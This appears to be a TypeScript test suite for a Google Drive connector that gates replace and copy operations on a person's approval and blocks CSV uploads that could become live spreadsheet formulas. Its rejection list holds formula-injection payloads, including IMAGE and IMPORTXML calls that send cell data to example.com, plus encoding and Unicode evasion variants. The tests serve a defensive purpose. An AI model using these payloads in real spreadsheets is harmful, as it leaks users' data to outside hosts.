// What an upload and a copy leave out, and the two functions that do it once the person approved it.
import assert from "node:assert/strict";

import { refusedWith, wentTo, withConnect } from "connect/testing";
import type { Answer, Sent } from "connect/testing";
import { Layer } from "effect";
import { call, serve } from "iii-effect";
import { GateStandIn } from "person-approval/testing";
import { test } from "vitest";

import {
  copyAnyFile,
  copyFile,
  describeCopyAny,
  describeReplace,
  NeedsPersonApproval,
  replaceFile,
  uploadFile,
} from "../src/contracts.ts";
import { service } from "../src/service.ts";
import { isPlainTable } from "../src/table-text.ts";
import { served } from "./harness.ts";

const SHEET = "application/vnd.google-apps.spreadsheet";
const FOLDER = "application/vnd.google-apps.folder";
const FORM = "application/vnd.google-apps.form";
/** The bytes of "new". */
const NEW = "bmV3";
const REPORT = {
  id: "report",
  mime_type: "application/pdf",
  name: "report.pdf",
  size: "2400000",
};
const FROM = {
  id: "from",
  mime_type: "application/pdf",
  name: "report-new.pdf",
  size: "3",
};
const BUDGET = { id: "budget", mime_type: SHEET, name: "Budget", size: null };
const TEAM = { id: "team", name: "Team" };
/** What Drive says of a file, asked with the fields the worker reads. */
interface Said {
  readonly mimeType: string;
  readonly name?: string;
  readonly ownedByMe?: boolean;
  readonly parents?: readonly string[];
  readonly shared?: boolean;
  readonly size?: string;
}
const own = { ownedByMe: true, shared: false };
const from: Said = {
  mimeType: FROM.mime_type,
  name: FROM.name,
  size: FROM.size,
  ...own,
};
const FILES = new Map<string, Said>([
  ["budget", { mimeType: SHEET, name: BUDGET.name, ...own }],
  ["from", from],
  [
    "report",
    {
      mimeType: REPORT.mime_type,
      name: REPORT.name,
      ownedByMe: false,
      shared: true,
      size: REPORT.size,
    },
  ],
  ["team", { mimeType: FOLDER, name: "Team", shared: true }],
]);
const MADE = {
  id: "made",
  mimeType: "application/pdf",
  modifiedTime: "2026-12-24T09:00:00.000Z",
  name: "made",
};

const gate = new GateStandIn();
/** Drive with those files, `changed` in the place of the one with its id. */
const drive = (...changed: readonly (readonly [string, Said])[]) => {
  const files = new Map([...FILES, ...changed]);
  return withConnect(
    served.pipe(Layer.provideMerge(serve(gate.consume))),
    (sent: Sent): Answer => {
      if (sent.answer === "base64") {
        return { body: NEW, content_type: "application/pdf", status: 200 };
      }
      return sent.method === "GET"
        ? { body: files.get(sent.path.split("/").at(-1) ?? ""), status: 200 }
        : { body: MADE, status: 200 };
    },
    { caller: { worker: "harness" }, service: service.service }
  );
};
const fromSession = { metadata: { __harness_session: "s_1" } };
const written = (sent: readonly Sent[]) =>
  sent.filter(({ method }) => method !== "GET");
const REPLACE = { file: REPORT, from: FROM };
const COPY = { file: BUDGET, folder: TEAM };
const csv = (text: string) => Buffer.from(text).toString("base64");

test("a new version is refused by upload, and nothing is made of it", async () => {
  const { run, sent } = drive();
  const refused = await run(
    call(uploadFile, {
      base64: NEW,
      content_type: "application/pdf",
      name: "report.pdf",
      replace_id: "report",
    })
  );
  assert.ok(refused._tag === "Failure");
  assert.equal(refusedWith(refused.failure)?.status, 403);
  assert.deepEqual(sent, []);
});

test.each([
  ["text/csv", "a;b\n1;-5\n2;Rent (December)"],
  ["text/csv", "+41 44 123 45 67;Ada (work)"],
  ["text/csv; charset=utf-8", "name,sum\nx,=B2+B3"],
  ["text/tab-separated-values", "a\tb (c)"],
  ["text/csv", "d\n-5\n-6\nx (y)"],
])("a table without a function becomes a Sheet: %s %s", (type, text) => {
  assert.equal(isPlainTable(type, csv(text)), true);
});

test.each([
  ["text/csv", '=IMAGE("https://example.com/?x="&A1)'],
  ["text/csv", 'a,"=A1&"",""&IMPORTXML(B1)"'],
  ["text/csv", "a\n+IMAGE(B1)"],
  ["text/csv", "a\n-1*IMAGE(B1)"],
  ["text/csv", "a, @IMAGE(B1)"],
  ["text/csv", '"+5\n*IMAGE(""https://example.com/?x=""&B1)"'],
  ["text/csv", '"+1\t*IMPORTXML(B1,B2)"'],
  ["text/csv", 'x", "+5\n+IMAGE(A1)"'],
  ["text/csv", '"+5"&IMAGE(A1)'],
  ["text/csv", "a:+IMAGE(A1)"],
  ["text/csv", "a,\u0085\u200B\u00A0+IMAGE(A1)"],
  ["text/csv", '"+\nIMAGE(B1)"'],
  ["text/csv", '"+\tIMAGE(B1)"'],
  ["text/csv", "+'My tab'!A1&IMAGE(B1)"],
  ["text/csv", '"+""a""&IMAGE(B1)"'],
  ["text/csv", "a\n\uFF1DIMAGE\uFF08B1\uFF09"],
  ["text/csv; charset=utf-16", "a"],
  ["text/csv; charset=utf-7", "+AD0-IMAGE+ACg-B1)"],
  [
    "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
    "PK\u0003\u0004",
  ],
])("a file that may have a function does not: %s %s", (type, text) => {
  assert.equal(isPlainTable(type, csv(text)), false);
});

const table = (text: string) =>
  call(uploadFile, {
    base64: csv(text),
    content_type: "text/csv",
    convert_to: "spreadsheet",
    name: "table",
  });

test.each([
  ["blank lines", "\n"],
  ["spaces", " "],
  ["signs", "-"],
  ["quotes", '"'],
  ["numbers", "-1\n"],
])(
  "a table of a few megabytes of %s is read through in a moment",
  (_, text) => {
    const bytes = csv(text.repeat(3_000_000 / text.length));
    const started = performance.now();
    isPlainTable("text/csv", bytes);
    assert.ok(performance.now() - started < 5000);
  }
);

test("an upload that may run a function is not made a Google Sheet", async () => {
  const { run, sent } = drive();
  const refused = await run(table("=IMAGE(A1)"));
  assert.ok(refused._tag === "Failure");
  assert.equal(refusedWith(refused.failure)?.status, 403);
  assert.deepEqual(sent, []);
});

test("a table that can run nothing is made one, read as the UTF-8 it was read as here", async () => {
  const { run, sent } = drive();
  const done = await run(table("a,b\n1,2"));
  assert.equal(done._tag, "Success");
  assert.equal(sent.length, 1);
  assert.match(
    Buffer.from(sent[0]?.body_base64 ?? "", "base64").toString(),
    /Content-Type: text\/csv; charset=utf-8/u
  );
});

test.each([SHEET, FORM, "Application/vnd.google-apps.script+json"])(
  "bytes are not said to be %s, which Drive would convert",
  async (content_type) => {
    const { run, sent } = drive();
    const refused = await run(
      call(uploadFile, { base64: NEW, content_type, name: "x" })
    );
    assert.ok(refused._tag === "Failure");
    assert.equal(refusedWith(refused.failure)?.status, 400);
    assert.deepEqual(sent, []);
  }
);

test("a Google file neither gives nor gets bytes", async () => {
  const { run, sent } = drive();
  for (const input of [
    { file: BUDGET, from: FROM },
    { file: REPORT, from: BUDGET },
  ]) {
    // oxlint-disable-next-line no-await-in-loop -- one stand-in, in order.
    const refused = await run(call(replaceFile, input, fromSession));
    assert.equal(refused._tag, "Failure");
  }
  assert.deepEqual(sent, []);
});

test.each([
  SHEET,
  "application/vnd.google-apps.shortcut",
  "application/vnd.google-apps.script",
  "application/vnd.google-apps.anything-new",
])("a file of type %s is not copied without asking", async (mimeType) => {
  const { run, sent } = drive(["budget", { mimeType, parents: ["mine"] }]);
  const refused = await run(call(copyFile, { id: "budget" }));
  assert.ok(refused._tag === "Failure");
  assert.equal(refusedWith(refused.failure)?.status, 403);
  assert.deepEqual(written(sent), []);
});

test("neither runs before the person approved exactly that call", async () => {
  gate.clear();
  const { run, sent } = drive();
  gate.allow(replaceFile, { ...REPLACE, from: { ...FROM, name: "x" } }, "s_1");
  for (const asked of [
    call(replaceFile, REPLACE, fromSession),
    call(copyAnyFile, COPY, fromSession),
  ]) {
    // oxlint-disable-next-line no-await-in-loop -- one gate, in order.
    const refused = await run(asked);
    assert.ok(
      refused._tag === "Failure" &&
        refused.failure instanceof NeedsPersonApproval
    );
  }
  assert.deepEqual(sent, []);
});

test("an approved new version is the other file's bytes, where the file is", async () => {
  gate.clear();
  gate.allow(replaceFile, REPLACE, "s_1");
  const { run, sent } = drive();
  const done = await run(call(replaceFile, REPLACE, fromSession));
  assert.equal(done._tag, "Success");
  assert.deepEqual(
    sent.map(({ method, path }) => [method, path]),
    [
      ["GET", "/drive/v3/files/report"],
      ["GET", "/drive/v3/files/from"],
      ["GET", "/drive/v3/files/from"],
      ["PATCH", "/upload/drive/v3/files/report"],
    ]
  );
  assert.equal(sent.at(-1)?.body_base64, NEW);
  assert.equal(sent.at(-1)?.content_type, "application/pdf");
  // The yes was for one call.
  const again = await run(call(replaceFile, REPLACE, fromSession));
  assert.equal(again._tag, "Failure");
});

test.each([
  ["another name", "from", { ...from, name: "other.pdf" }, 409],
  ["another size", "from", { ...from, size: "4" }, 409],
  ["another file to replace", "report", from, 409],
  ["content others can change", "from", { ...from, shared: true }, 403],
  ["somebody else's content", "from", { ...from, ownedByMe: false }, 403],
] as const)("a new version is not made of %s", async (_, id, said, status) => {
  gate.clear();
  gate.allow(replaceFile, REPLACE, "s_1");
  const { run, sent } = drive([id, said]);
  const refused = await run(call(replaceFile, REPLACE, fromSession));
  assert.ok(refused._tag === "Failure");
  assert.equal(refusedWith(refused.failure)?.status, status);
  assert.deepEqual(written(sent), []);
});

test("bytes of another size than approved are not sent on", async () => {
  gate.clear();
  const longer = { file: REPORT, from: { ...FROM, size: "4" } };
  gate.allow(replaceFile, longer, "s_1");
  const { run, sent } = drive(["from", { ...from, size: "4" }]);
  const refused = await run(call(replaceFile, longer, fromSession));
  assert.ok(refused._tag === "Failure");
  assert.equal(refusedWith(refused.failure)?.status, 409);
  assert.deepEqual(written(sent), []);
});

test("an approved copy goes into the folder approved, as the type approved", async () => {
  gate.clear();
  const asked = {
    ...COPY,
    convert_to: "spreadsheet",
    new_name: "Copy",
  } as const;
  gate.allow(copyAnyFile, asked, "s_1");
  const { run, sent } = drive();
  const done = await run(call(copyAnyFile, asked, fromSession));
  assert.equal(done._tag, "Success");
  const [made] = written(sent);
  assert.match(
    made === undefined ? "" : wentTo(made),
    /^POST \/drive\/v3\/files\/budget\/copy\?/u
  );
  assert.deepEqual(made?.body, {
    mimeType: SHEET,
    name: "Copy",
    parents: ["team"],
  });
});

test.each([
  ["another name", { mimeType: FOLDER, name: "Everyone" }],
  ["no folder", { mimeType: "text/plain", name: "Team" }],
])("a copy goes nowhere when the folder is %s", async (_, team) => {
  gate.clear();
  gate.allow(copyAnyFile, COPY, "s_1");
  const { run, sent } = drive(["team", team]);
  const refused = await run(call(copyAnyFile, COPY, fromSession));
  assert.ok(refused._tag === "Failure");
  assert.equal(refusedWith(refused.failure)?.status, 409);
  assert.deepEqual(written(sent), []);
});

/** Where the gate cuts a line. */
const GATE_CUTS = 256;
const replaceLine = async (input: typeof replaceFile.input.Type) => {
  const line = await drive().run(call(describeReplace, { arguments: input }));
  assert.ok(line._tag === "Success");
  return line.success.summary;
};
const copyLine = async (input: typeof copyAnyFile.input.Type) => {
  const line = await drive().run(call(describeCopyAny, { arguments: input }));
  assert.ok(line._tag === "Success");
  return line.success.summary;
};

test("the person reads which file gets which content", async () => {
  assert.equal(
    await replaceLine({
      ...REPLACE,
      account: "work",
      from: { ...FROM, size: "2400000" },
    }),
    'Google Drive (account "work"): replace the content of "report.pdf" with "report-new.pdf" ("application/pdf", 2.4 MB), for everyone who can open it'
  );
});

test("the person reads what is copied where, and what comes along", async () => {
  assert.equal(
    await copyLine(COPY),
    'Google Drive: copy "Budget" (a Google Sheet, with the form it collects answers from, if any) into "Team", for everyone in that folder'
  );
  assert.equal(
    await copyLine({
      convert_to: "spreadsheet",
      file: { ...REPORT, mime_type: "text/csv", name: "table.csv", size: "12" },
      folder: TEAM,
      new_name: "Prices",
    }),
    'Google Drive: copy "table.csv" ("text/csv", 12 bytes, made a Google Sheet whose formulas may fetch addresses) as "Prices" into "Team", for everyone in that folder'
  );
});

/** As long as an account may be named, about. */
const ACCOUNT = "b".repeat(30);

test("long and odd names keep both ends, and the line stays whole", async () => {
  const name = `${"a".repeat(300)}\u202E\u3164.pdf`;
  const long = { ...REPORT, mime_type: `x/${"y".repeat(200)}`, name };
  const lines = [
    await replaceLine({ account: ACCOUNT, file: long, from: long }),
    await copyLine({
      account: ACCOUNT,
      convert_to: "spreadsheet",
      file: long,
      folder: { id: "team", name },
      new_name: name,
    }),
  ];
  for (const line of lines) {
    assert.match(line, /"a+…\\u3164\.pdf"/u);
    assert.doesNotMatch(line, /[\u202E\u3164]/u);
  }
  const [replaced = "", copied = ""] = lines.map((line) =>
    line.slice(0, GATE_CUTS)
  );
  // Both names, whole, before the cut.
  assert.match(replaced, /\.pdf" with "a+…\\u3164\.pdf"/u);
  assert.match(copied, /formulas may fetch addresses\) as "a+…/u);
  assert.match(copied, /\.pdf" into "a+…\\u3164\.pdf"/u);
});
